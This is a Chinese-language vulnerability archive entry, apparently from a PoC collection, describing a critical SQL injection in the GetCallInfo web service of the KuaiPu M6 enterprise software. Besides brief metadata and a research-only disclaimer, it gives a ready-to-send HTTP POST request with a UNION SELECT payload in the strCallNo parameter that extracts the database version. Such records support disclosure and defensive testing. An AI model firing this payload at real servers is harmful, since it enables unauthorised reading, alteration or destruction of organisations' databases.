---
title: 快普M6 /WebService/SeatManageService.asmx/GetCallInfo SQL 注入漏洞
cve: ''
severity: 严重
type: AI,SQL注入
vendor: ''
product: 快普M6
published: '2025-08-29'
poc: Public
language: http
source: https://gobysec.net/updates#KuaiPu
biupoc_url: https://poc.biu.life/ti/-bKt5NLExFpsz1Zh5HUH8TConHmkyvtn7B3Z2CJ_UJyhNVENVxR37vqioFn2ChG6gzkP-fWrFzuWhO5he6XkLUy1hFtII_adJRABnM4AdgvXHOac2JzDJmYlRSQW
references:
- https://www.wlaqsys.com/archives/12795
- https://blog.csdn.net/2401_84969291/article/details/138867396
---

# 快普M6 /WebService/SeatManageService.asmx/GetCallInfo SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-bKt5NLExFpsz1Zh5HUH8TConHmkyvtn7B3Z2CJ_UJyhNVENVxR37vqioFn2ChG6gzkP-fWrFzuWhO5he6XkLUy1hFtII_adJRABnM4AdgvXHOac2JzDJmYlRSQW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：AI,SQL注入
- **影响产品**：快普M6
- **收录日期**：2025-08-29
- **PoC 状态**：Public

## 描述

快普M6 是一款企业管理软件，其 /WebService/SeatManageService.asmx/GetCallInfo 接口存在 SQL 注入漏洞。攻击者可以通过构造恶意的 SQL 查询语句，未经授权地访问数据库中的敏感信息，可能导致数据泄露、篡改或破坏。

## PoC

```http
POST /WebService/SeatManageService.asmx/GetCallInfo HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

strCallNo=a%27+UNION+ALL+SELECT+NULL%2CNULL%2C%40%40VERSION--
```

独立文件：[`pocs/2025/2025_快普m6-webservice-seatmanageservice-asmx-getcallinfo-sql-注入漏洞.http`](../../pocs/2025/2025_快普m6-webservice-seatmanageservice-asmx-getcallinfo-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#KuaiPu
- https://www.wlaqsys.com/archives/12795
- https://blog.csdn.net/2401_84969291/article/details/138867396
